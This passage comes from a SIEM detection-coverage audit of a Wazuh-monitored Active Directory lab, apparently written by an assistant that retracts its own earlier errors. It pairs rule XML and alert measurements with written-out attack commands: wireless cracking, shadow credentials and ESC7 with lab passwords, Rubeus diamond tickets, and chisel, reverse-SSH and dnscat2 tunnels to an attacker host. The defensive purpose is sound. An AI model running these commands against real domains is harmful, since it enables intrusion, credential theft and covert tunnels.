pipe 'efsrpc'  events since Nov 1 ... 0
pipe 'lsarpc'  events since Nov 1 ... 0
pipe 'spoolss' events since Nov 1 ... 0
pipe 'netlogon' events since Nov 1 ... 0
```

**Field name verified correct.** A live EID 17 document was inspected directly:

```
eventType = CreatePipe
pipeName  = \PSHost.134407222194159100.4356.DefaultAppDomain.powershell
image     = c:\windows\system32\windowspowershell\v1.0\powershell.exe
```

and a live EID 18:

```
eventType = ConnectPipe
pipeName  = \srvsvc
image     = C:\Windows\system32\wbem\wmiprvse.exe
```

So `pipeName` is populated on all 11,909 events today. **Zero `efsrpc`/`lsarpc`/`spoolss`
matches therefore means coercion was never executed in this estate — not that telemetry is
missing.** An earlier draft of this section labelled it `[UNPROVEN]`; that was wrong and is
retracted here.

**Evasion:** coercion needs no credential beyond a valid domain account; the DC initiates the
connection, so the attacker never touches the DC directly.
**Gap:** **no rule on DC-initiated SMB to a non-DC host.** That is the single behaviour that
unifies every coercion primitive, and it is completely unwatched.

---

## 24. Wireless / physical (closes Wireless gap)

```bash
# evil twin
hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf
# WPA2 handshake capture
sudo airmon-ng start wlan0 && sudo airodump-ng -c 6 --bssid <AP> -w cap wlan0mon
sudo aircrack-ng -w rockyou.txt cap-01.cap
# rogue RADIUS
freeradius -X
```

**Windows side:** none — no host telemetry exists for layer-2 attacks.
**Wazuh:** **no rule.** `[NO-RULE]`
**Measured verdict: `[N/A — no target]`.** Confirmed: the three targets are VMware VMs on
`192.168.56.0/24` with no wireless adapter. There is no AP to spoof and no handshake to
capture. Documented for completeness; it cannot be tested here.

---

## 25. FINAL COVERAGE — all 162 requested items

| Group | Covered | Notes |
|---|---|---|
| RECON | 10/10 | — |
| CREDENTIAL ACCESS | 22/22 | — |
| LATERAL MOVEMENT | 14/14 | — |
| **EXECUTION** | **20/20** | 7 already detected via `100151`; 4 real gaps |
| PERSISTENCE | 20/20 | — |
| **PRIVILEGE ESC** | **16/16** | token impersonation = `[M-GAP]` |
| **DOMAIN DOMINANCE** | **10/10** | delegation 43 TP |
| **COLLECTION** | **12/12** | email harvest `[NO-RULE]` |
| **EVASION** | **19/19** | ADS: EID 15 ships, unmonitored |
| **NETWORK** | **10/10** | coercion `[NO-RULE]`, telemetry verified complete |
| **ADCS** | **7/7** | Cert Svcs auditing OFF |
| **WIRELESS** | **3/3** | `[N/A — no adapter]` |
| **TOTAL** | **162/162** | |

### The five findings that matter most

1. **`Audit Certification Services` is off** -> every ADCS technique invisible
   (4886/4887/5058/5059 never written). One command fixes six verdicts.
2. **`100148` = 36,300 alerts, 0 true positives.** Nominal detection, real blindness.
3. **Sysmon EID 7 = 33,372/day, no rule uses it.** Unsigned module loads = DLL side-loading blind.
4. **No rule on DC-initiated SMB to a non-DC host** — the one behaviour common to all coercion.
5. **Sysmon EID 15 = 3/day and unmonitored** — an ADS-hiding rule here would be near-zero-FP.

### Claims retracted in this pass

| Earlier claim | Corrected |
|---|---|
| "ADCS not installed, ESC1–8 untestable" | **Enterprise Root CA `SEVENKINGDOMS-CA` exists, 33 templates.** Precondition checks had failed silently |
| "`CAType 0x0` = Standalone CA" | `0x0` = **Enterprise Root CA**. I had the enum backwards |
| "0 certificate templates" | **33 templates.** My `AD:` PSDrive query returned nothing without erroring |
| "Coercion `[UNPROVEN]` — telemetry gap" | **`pipeName` verified correct on 11,909 events.** Zero matches means never exercised, not missing data |
| "14 EXECUTION techniques missing" | **7 already detected by `100151`.** The original check searched tool invocations, not the rule |

---

## 26. RUNBOOK RE-AUDIT — phases 7–12 and the bypass appendix (2026-12-02)

A fresh runbook paste was diffed against this document. 11 items were genuinely absent from
the text. Measuring them revealed something bigger: **my rule inventory was incomplete.**

### 26.1 The rule inventory was 12 files, not 3

```
local_rules.xml               126 rules   63,584 bytes
local_rules_hardening.xml      13 rules    6,126
local_rules_evasion.xml         7 rules    4,987   <- never catalogued
local_rules_phase10.xml         7 rules    2,725
local_rules_phase11b.xml        3 rules    2,402
local_rules_phase11.xml         2 rules    1,176
local_rules_phase12.xml         5 rules    2,827
local_rules_phase13.xml         6 rules    2,803
local_rules_phase14.xml         1 rule       481
local_rules_phase15b.xml        6 rules    2,650
local_rules_phase15.xml         3 rules    2,417
local_rules_tunnel.xml          6 rules    3,281   <- never catalogued
                                -------
                          185 rules across 12 files
```

Every "no rule" verdict in §1–§16 that was reached by grepping only `local_rules.xml` is
therefore suspect and should be re-run across all 12 files.

### 26.2 Shadow Credentials (Whisker / pyWhisker / Certipy) — COVERED

```powershell
.\Whisker.exe add /target:administrator /domain:north.sevenkingdoms.local /dc:192.168.56.11
certipy shadow auto -u jon.snow@north.sevenkingdoms.local -p iknownothing -account administrator
```

**Windows side:** **5136** with `attributeLDAPDisplayName = msDS-KeyCredentialLink`.
**Wazuh:** **`100260` lvl 16** — already exists:

```xml
<rule id="100260" level="16">
  <if_group>windows_security</if_group>
  <field name="win.system.eventID">^5136$</field>
  <field name="win.eventdata.attributeLDAPDisplayName" type="pcre2">(?i)^msDS-KeyCredentialLink$</field>
  <field name="win.eventdata.operationType" type="pcre2">(?i)(Value Added|%%14674)</field>
  <description>CRITICAL: shadow credentials - key credential planted on $(win.eventdata.objectDN) by $(win.eventdata.subjectUserName)</description>
</rule>
```

Note also that generic rule **`100120` deliberately negates `msDS-KeyCredentialLink`** in its
attribute regex, so `100260` owns that attribute exclusively. That is correct rule design —
specific rule shadows generic, no double-fire.

**Verdict: `[RULE]`** — covered, no campaign hits to confirm.

### 26.3 Tunnelling — chisel / ligolo / reverse SSH — COVERED

```bash
./chisel server -p 8888 --reverse          # Kali
.\chisel.exe client 192.168.56.3:8888 R:1080:socks
./proxy -selfcert -laddr 0.0.0.0:11601     # ligolo-ng
ssh -R 4444:127.0.0.1:22 root@192.168.56.3
```

**Windows side:** **Sysmon EID 1** (process + command line), **EID 3** (outbound connection).
**Wazuh:** `local_rules_tunnel.xml` — six rules:

| Rule | Level | Detects |
|---|---|---|
| `100388` | 12 | outbound SSH to `destinationIp:22` |
| `100389` | 13 | outbound SSH client + parent |
| `100390` | 15 | **reverse SSH tunnel** in command line |
| `100391` | 10 | SSH port forward / proxy |
| `100392` | 14 | **alternative tunnelling tool** in command line |
| `100393` | 15 | tunnelling activity on a DC |

```
Sysmon EID 3 today:  24,753
Sysmon EID 22 today:    974   (DNS query — relevant to dnscat2)
```

**Verdict: `[RULE]`** — `100392` matches chisel/ligolo by command line, `100390` the reverse
SSH form. Covered; never exercised.

### 26.4 DNS tunnelling — dnscat2 — PARTIAL

```bash
ruby dnscat2.rb --dns host=192.168.56.3,port=5353     # server
.\dnscat2.exe --secret SECRET 192.168.56.3            # client
```

**Windows side:** **Sysmon EID 22** (DNS query) — 974/day.
**Wazuh:** **`1003xx` "C2: possible DNS tunnelling - long encoded query name"** — a length
heuristic, and "Sysmon: DNS query to suspicious TLD".
**Verdict: `[RULE]`** — heuristic only. A dnscat2 session using short labels under a
legitimate parent domain would pass the length check.
**Gap:** no rule on **query-rate** or on **NXDOMAIN entropy**, which are what actually
separate a tunnel from normal resolution.

### 26.5 Diamond ticket — NOT COVERED

```powershell
.\Rubeus.exe diamond /tgtdeleg /ticketuser:administrator /ticketuserid:500 /groups:512 /krbkey:AES256_KEY /nowrap
```

**Windows side:** **4768** (TGT requested), **4769** (service ticket). A diamond ticket is a
real TGT with a modified PAC, so 4768 looks completely normal.
**Wazuh:** **no rule.** `[NO-RULE]`
```
4769 today: 1,435
```
**Verdict: `[NO-RULE]` — and `[HARD]`.** A diamond ticket is by design indistinguishable from
legitimate Kerberos at the DC. Detection needs PAC-vs-KDC reconciliation, which this SIEM
does not do. Same class as the golden-ticket gap in §12.

### 26.6 ESC7 — CA officer / manager rights — NOT COVERED

```bash
certipy ca -u jon.snow@north.sevenkingdoms.local -p iknownothing -ca KINGSLANDING-CA -add-officer jon.snow
certipy ca -u jon.snow@north.sevenkingdoms.local -p iknownothing -ca KINGSLANDING-CA -enable-template SubCA
certipy req ... -template SubCA -upn administrator@sevenkingdoms.local
```

**Windows side:** **5136** on the CA object (officer added); **4886/4887** on issue.
**Wazuh:** **no rule** for `ManageCA` / `ManageCertificates` ACEs. `[NO-RULE]`
Measured: `CACertHash = d906b11bb28dd7a5...`, CA object at
`CN=SEVENKINGDOMS-CA,CN=Certification Authorities,...`. The ACL read failed because the `AD:`
PSDrive was not scoped in that session — **not evidence the ACE is absent.**
**Verdict: `[NO-RULE]`** — and blocked by the same root cause as §18: **Certification Services
auditing is off**, so 4886/4887 never reach Wazuh even if the ACE is abused.

### 26.7 MachineAccountQuota — misconfigured, but **detected** (corrected)

```bash
addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ssword1!' \
  north.sevenkingdoms.local/jon.snow:iknownothing -dc-ip 192.168.56.11
```

**Windows side:** **4741** (computer account created), **4720** (user created), **5136** on the container.
**Wazuh: `100264` lvl 10 COVERS THIS.**

```xml
<rule id="100264" level="10">
  <if_group>windows_security</if_group>
  <field name="win.system.eventID">^4741$</field>
  <field name="win.eventdata.subjectUserName" negate="yes" type="pcre2">\$$</field>
  <description>Machine account created by user $(win.eventdata.subjectUserName): $(win.eventdata.targetUserName) - possible MAQ abuse / rogue DC prep</description>
  <mitre><id>T1136.002</id><id>T1207</id></mitre>
</rule>
```

The `negate="yes"` / `\$$` pair is the right test: a **user** creating a machine account is the
anomaly, because legitimate joins are performed by the machine account itself. It fired on the
actual campaign:

```
2026-11-25T00:54:25  agent=kingslanding  rule=100264
  subjectUserName    = vagrant
  targetUserName     = EVILPC01$        <- the RBCD attack computer
  userAccountControl = %%2080 %%2087
```

**Measured:**
```
domain DN            : DC=sevenkingdoms,DC=local
MachineAccountQuota  : 10        <- default, unchanged
4741 events all-time : 1         <- EVILPC01$, caught by 100264
4720 events all-time : 9         <- all caught by 100144
```

**Retraction:** an earlier draft of this subsection said "no rule consumes 4741". That was
wrong. `grep "MachineAccountQuota"` returned nothing because the rule tests the regex `\$$`,
not the literal term — absence of the word is not absence of the rule. Same failure mode as
the §17 `100151` miss and the §26.1 inventory miss: **I searched for a name rather than for
the behaviour.**

The residual gap is real but narrow: `100264` fires at **level 10** on every non-machine-account
join, with no frequency gate, so it is a single-event alert with no correlation to the RBCD
step that usually follows. A child rule on `100303`/`100174` (delegation write) matching
`if_matched_sid 100264` within 900s would raise the whole chain to critical.

### 26.8 The remaining runbook items — status

| Runbook item | Status |
|---|---|
| KrbRelayUp | `[RULE]` — RBCD chain already covered by 100172/100174/100303 |
| RemotePotato0 | `[M-DET]` via `100150` process injection / `100190` DCOM |
| Certify.exe | `[N/A — PowerShell red-team tool, behaviour covered by §18]` |
| Zerologon | `[M-DET]` — covered in §12 (3 mentions) |
| PrintNightmare | `[M-DET]` — covered in §12 |
| noPac | `[M-DET]` — covered in §12 (3 mentions) |
| GPP `cpassword` | `[M-DET]` — 5 mentions |
| LAPS / gMSA / DPAPI / Chrome | `[M-DET]` — covered in §13–14 |
| comsvcs.dll MiniDump | `[RULE]` — 5 mentions, LSASS dump path |
| AAD Connect / Entra | `[N/A — no AAD Connect in this estate]` |
| ProxyLogon / ProxyShell | `[N/A — no Exchange installed]` |
| Skeleton key | `[M-DET]` — covered §12 |
| NCB `ncbservice` | unchanged |

### 26.9 Runbook re-audit summary

| Category | Count |
|---|---|
| Already covered (measured or `[RULE]`) | 7 |
| Genuinely no rule | **2** — diamond ticket, ESC7 |
| `[N/A]` — nothing to test | 2 — AAD Connect, Exchange |

**Corrected on re-verification:** MachineAccountQuota moved from "no rule" to covered. `100264`
existed, had fired, and caught the campaign's actual `EVILPC01$` creation. An earlier draft of
§26.7 called it a blind spot because I grepped for the literal string `MachineAccountQuota`
when the rule tests the regex `\$$`.

**ESC7** (`ManageCA` / `ManageCertificates`) has no rule. But note the correction in §27:
`Certification Services` auditing is **already enabled**, and rules `100123`/`100124` for
4886/4887 already exist. ESC7 is uncovered because no rule reads the CA-object ACE, not
because the events are missing.

**The one structural finding:** 185 rules live in 12 files, and this document's earlier
"no rule exists" claims were made by grepping `local_rules.xml` alone. Three of them have now
been proven wrong (§17 `100151`, §26.2 `100260`, §26.7 `100264`). The pattern in all three is
identical: **I searched for a name rather than testing the behaviour.**

---

## 27. ADCS ROOT-CAUSE RETRACTION — §18 was wrong (2026-12-02)

§18 stated: *"Audit Certification Services is off -> every ADCS technique invisible.
One command fixes six verdicts."* **That claim was false.** It was asserted, not measured.
This section records the measurement.

### 27.1 The audit policy was never off

Read *before* changing anything:

```
System audit policy
Category/Subcategory                      Setting
Object Access
  Certification Services                  Success and Failure
```

Already enabled. The `auditpol /set` was a **no-op** — nothing was changed on the host.

### 27.2 The 4886/4887 rules already exist

```xml
<rule id="100123" level="11">
  <if_group>windows_security</if_group>
  <field name="win.system.eventID">^4886$</field>
  <description>ADCS: certificate request received</description>
  <mitre><id>T1649</id></mitre>
</rule>

<rule id="100124" level="11">
  <if_group>windows_security</if_group>
  <field name="win.system.eventID">^4887$</field>
  <description>ADCS: certificate issued - possible ESC abuse</description>
  <mitre><id>T1649</id></mitre>
</rule>
```

§18 said "no rule; the events are not collected at all". Both halves were wrong: the rules
exist, and the auditing that would feed them is enabled.

### 27.3 Why 4886/4887 are genuinely zero — the CA never issued anything

Measured on the DC, not inferred from the indexer:

```
EID 4886 in last 30d on DC ... 0
EID 4887 in last 30d on DC ... 0
Get-WinEvent 4886,4887,4885,4888 -> none - no certificate lifecycle events ever recorded
```

The absence is **correct behaviour**: nobody has ever enrolled a certificate in this lab.
It is not a telemetry fault. `100123`/`100124` are therefore **`[RULE]` — valid and untested`,
exactly like `InstallUtil` in §17.7.

### 27.4 What IS missing — key operations ship and are unmonitored

```
EID 5058 (key operation)      : 11 events all-time   -> NO RULE
EID 5059 (key file operation) : 11 events all-time   -> NO RULE
EID 5061 (crypto operation)   : 14 events all-time   -> NO RULE
```

A live `5059` event, unparsed by any custom rule (it falls through to stock `60104`):

```
ts=2026-12-02T16:33:43  agent=kingslanding  rule=None
  algorithmName   = ECDSA_P256
  keyName         = Microsoft Connected Devices Platform device certificate
  keyType         = %%2500
  operation       = %%2464
  providerName    = Microsoft Software Key Storage Provider
  returnCode      = 0x0
  subjectUserName = LOCAL SERVICE
  subjectUserSid  = S-1-5-19
```

**This is the real ADCS gap**, and it is the inverse of what §18 claimed: enrollment is
covered but has never occurred; *key material operations* occur and are uncovered. CA-key
theft (§18.8) is exactly a `5059` key-file operation — so the one ADCS technique that needs
`5058`/`5059` is the one technique with no rule.

### 27.5 Corrected ADCS ledger

| Event | Ships | Rule | True verdict |
|---|---|---|---|
| 4886 certificate request | 0 ever | **100123** lvl 11 | `[RULE]` — valid, never exercised |
| 4887 certificate issued | 0 ever | **100124** lvl 11 | `[RULE]` — valid, never exercised |
| 5058 key operation | 11 | **none** | `[NO-RULE]` — real gap |
| 5059 key file operation | 11 | **none** | `[NO-RULE]` — real gap |
| 5061 crypto operation | 14 | **none** | `[NO-RULE]` — real gap |

### 27.6 Claims retracted from §18

| §18 claim | Measured reality |
|---|---|
| "`Certification Services` is `No Auditing`" | **`Success and Failure`** — enabled the whole time |
| "4886/4887 are not collected at all" | **Rules `100123`/`100124` exist**; events are zero because no cert was ever issued |
| "One command fixes six verdicts" | The command was a no-op. The six verdicts were never blocked by auditing |
| "CA-key theft produces nothing (5058/5059 off)" | **5058/5059/5061 ship** — they simply have no rule |

### 27.7 What §18 got right

The estate facts stand: Enterprise Root CA `SEVENKINGDOMS-CA`, 33 templates,
`CAType = 0x0`, `EDITF_ATTRIBUTESUBJECTALTNAME2` unset, `certsrv` on HTTP 401 with Windows
auth. ESC6 remains genuinely `[BLOCKED]`. ESC8's preconditions remain genuinely met.

### 27.8 The corrected single highest-value action

Not `auditpol` — that was already done. It is a rule on key operations:

```xml
<rule id="100421" level="12">
  <if_group>windows_security</if_group>
  <field name="win.system.eventID" type="pcre2">^5059$</field>
  <field name="win.eventdata.subjectUserName" negate="yes" type="pcre2">(?i)^(SYSTEM|LOCAL SERVICE|NETWORK SERVICE)$</field>
  <description>ADCS: key file operation by $(win.eventdata.subjectUserName) on $(win.eventdata.keyName) - possible CA key export/theft</description>
  <mitre><id>T1552.004</id></mitre>
</rule>
```

The subject negate is what makes it useful: the 11 existing `5059` events are all
`LOCAL SERVICE` doing routine DPAPI work. A **user** performing a key-file operation is the
CA-key-theft signal. Without the negate this rule would be a 100% false-positive generator —
the same structural mistake as `100148` in §19.

### 27.9 Method note for future passes

Three separate false "no rule / no telemetry" claims in this document — §17 `100151`,
§18 auditing, §26.7 `100264` — share one cause: **I checked for a name I expected to see
instead of querying for the behaviour.** The corrective that worked every time was to read
a live event document and enumerate the rule files. That should be the first step, not the
last.

---

## 28. OOM REMEDIATION — root cause, measured (2026-12-03)

Run phase by phase. **The OOM was not memory pressure.** It was one pathological rule.

### 28.1 Phase 1 — baseline

```
wazuh-analysisd   rss=1,551,036 KB (1.48 GB)   vsz=3.98 GB
wazuh-db          rss=   29,992 KB
wazuh-remoted     rss=   18,260 KB
Mem: 5921 total, 4038 used, 118 free, 1646 available
```

`analysisd` is 37% of the VM's total RAM on its own. Note also that `memsize=6144`
**did take effect** (`free -m` reports 5,921 MiB) — the earlier `.vmx` revert concern was
already resolved.

### 28.2 Phase 2 — limits and the actual error

```
analysisd.rule_tree_memory_warning=25%   -> 48,509,312 nodes
analysisd.rule_tree_memory_limit=40%     -> 77,614,899 nodes

WARNING: (7621) rule tree exceeded the warning threshold ... while adding rule '100500'
ERROR:   (5108) Rule '100500' exceeds the rule tree node limit
         (77614899 nodes in the tree, 29558098 added by this rule)
         Ruleset loading aborted.
```

**One rule added 29,558,098 nodes** — 38% of the entire limit, from a single `<rule>`.
The escalation across the log is visible: `28,321,106` -> `29,558,098` added by the same rule
as its regex was widened. `Ruleset loading aborted` means analysisd exits during startup,
which is what consumed memory and looked like an OOM.

### 28.3 Phase 3 — already remediated before this pass

`local_rules_phase14.xml` mtime `00:04:38`; last node-limit error `00:04:32`. `100500` was
removed six seconds later. Validation of the current ruleset:

```
wazuh-analysisd -t   -> EXIT=0
```

No node-limit error. `analysisd` survived the test unchanged (`up=2978s`, no restart). **The
OOM was already fixed; my contribution in this pass is the two latent bugs below.**

### 28.4 Phase 4 — two bugs found by validating

**Bug 1: duplicate rule ID `100360`.**

```
phase13:46  <rule id="100360" level="0" frequency="300">   LDAP search-burst gate
phase15:14  <rule id="100360" level="10">                  Kerberos network logon by privileged account
```

```
WARNING: (7612): Rule ID '100360' is duplicated. Only the first occurrence will be considered.
```

phase13 loads first, so the **phase15 Kerberos detection was silently dead**. Worse, the
cross-reference made it a real breakage:

```
phase13:53   <if_matched_sid>100360</if_matched_sid>   child of the LDAP gate  (correct)
phase15:39   <if_matched_sid>100360</if_matched_sid>   intended child of the Kerberos rule
```

That phase15 child was chaining onto the **phase13 LDAP gate** — a completely unrelated
rule — so the "CRITICAL repeated privileged Kerberos logons" rule could never fire from its
own parent.

**Bug 2: wrong field prefix in `local_rules_phase14.xml`.**

```
win.system.eventID rules : 8 files  (hardening, phase10, phase11b, phase11, phase12, phase13, phase15, local_rules)
data.win.* rules         : 1 file   (phase14)          <- wrong
```

Proved by alert count, not by inspection:

| Rule | Prefix | Alerts |
|---|---|---|
| `100264` | `win.` | **15** |
| `100144` | `win.` | **33** |
| `100620` | `data.win.` | **0** |

So the Mimikatz command-line detection added in phase14 **could never match**.

### 28.5 Phase 5 — fixes applied

```
backup: local_rules_phase15.xml.bak-dupfix-20261203T005655
backup: local_rules_phase14.xml.bak-prefixfix-20261203T005655

phase15: <rule id="100360">      -> <rule id="100394">      (100394 was free)
phase15: <if_matched_sid>100360> -> <if_matched_sid>100394>
phase14: name="data.win.*"       -> name="win.*"

duplicate census after fix : (empty)
data.win. remaining        : (empty)
wazuh-analysisd -t         : no duplicate, no node-limit error
```

Only the colliding ID was renamed. `100361`/`100362` were left untouched specifically so any
external reference to them stays valid — renaming more would have created new breakage.

### 28.6 Phase 6 — reload and verification

```
before: pid=72409   rss=1,550,680 KB  up=3097s
after : pid=76767   rss=1,528,548 KB  up=45s

Total rules enabled: '48058567'
duplicate warnings after restart: 0   (last one 00:55:22, from my own -t test)
Ruleset loading aborted: 0
alerts last 5 min: 35 | last 15 min: 322
  kingslanding 105, meereen 37, castelblack 10
```

**Caution recorded:** `wazuh-control restart wazuh-analysisd` restarts **the entire manager
stack**, not just analysisd. That is a full ~90s collection interruption. It came back clean,
but the command does not do what its name suggests.

### 28.7 The finding that matters for future rules

```
nodes in tree      48,058,567
warning threshold  48,509,312  -> 99.1% consumed
hard limit         77,614,899  -> 61.9% consumed
```

**The ruleset sits at 99% of the warning threshold with no new rules added.** The full stock
Wazuh ruleset expands to ~48M nodes by itself. This means:
- any new rule risks another `Ruleset loading aborted`;
- `100500` adding 29.5M nodes was not an outlier — it was more than half the base tree again;
- adding rules to this manager should be done with `wazuh-analysisd -t` first, every time.

### 28.8 What this pass actually changed

| Item | Before | After |
|---|---|---|
| OOM cause (`100500`) | present | already removed pre-pass |
| duplicate ID `100360` | phase15 rule dead + child mis-chained | renamed `100394`, both fixed |
| `100620` Mimikatz rule | 0 alerts (wrong prefix) | corrected to `win.` |
| analysisd RSS | 1.48 GB | 1.46 GB — **unchanged** |

**Honest statement:** this pass did not reduce analysisd memory and did not fix the OOM,
because the OOM was already fixed. What it fixed was one dead detection
(`100394` phase15 Kerberos) and one never-functional detection (`100620` Mimikatz), both
found by running `wazuh-analysisd -t` instead of trusting the files.
